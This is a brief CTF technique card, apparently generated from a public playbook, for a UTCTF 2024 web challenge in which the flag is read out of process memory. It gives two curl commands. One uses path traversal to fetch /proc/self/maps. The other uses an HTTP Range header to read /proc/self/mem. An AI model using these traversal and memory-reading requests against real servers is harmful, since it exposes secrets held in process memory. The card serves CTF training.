# CTF Web - Auth & Access Control Attacks - proc/self/mem via HTTP Range Requests (UTCTF 2024)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A6125E5749F53A99`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-and-access.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#procselfmem-via-http-range-requests-utctf-2024
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(Home on the Range): Flag loaded into process memory then deleted from disk.

## Concept

Apply the documented proc/self/mem via HTTP Range Requests (UTCTF 2024) technique when a challenge shows the same pattern.

## Objective

Apply the documented proc/self/mem via HTTP Range Requests (UTCTF 2024) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- (Home on the Range): Flag loaded into process memory then deleted from disk.
- proc/self/mem via HTTP Range Requests (UTCTF 2024)

## Tools

curl

## Phases

### analysis: Recognize proc/self/mem via HTTP Range Requests (UTCTF 2024)

(Home on the Range): Flag loaded into process memory then deleted from disk.

### exploitation: proc/self/mem via HTTP Range Requests (UTCTF 2024)

Apply the documented proc/self/mem via http range requests (utctf 2024) technique with challenge-specific parameters and inspect the result.

```bash
# Get memory ranges
curl 'http://target/../../proc/self/maps'
# Read specific memory range
curl -H 'Range: bytes=94200000000000-94200000010000' 'http://target/../../proc/self/mem'
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-and-access.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#procselfmem-via-http-range-requests-utctf-2024

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
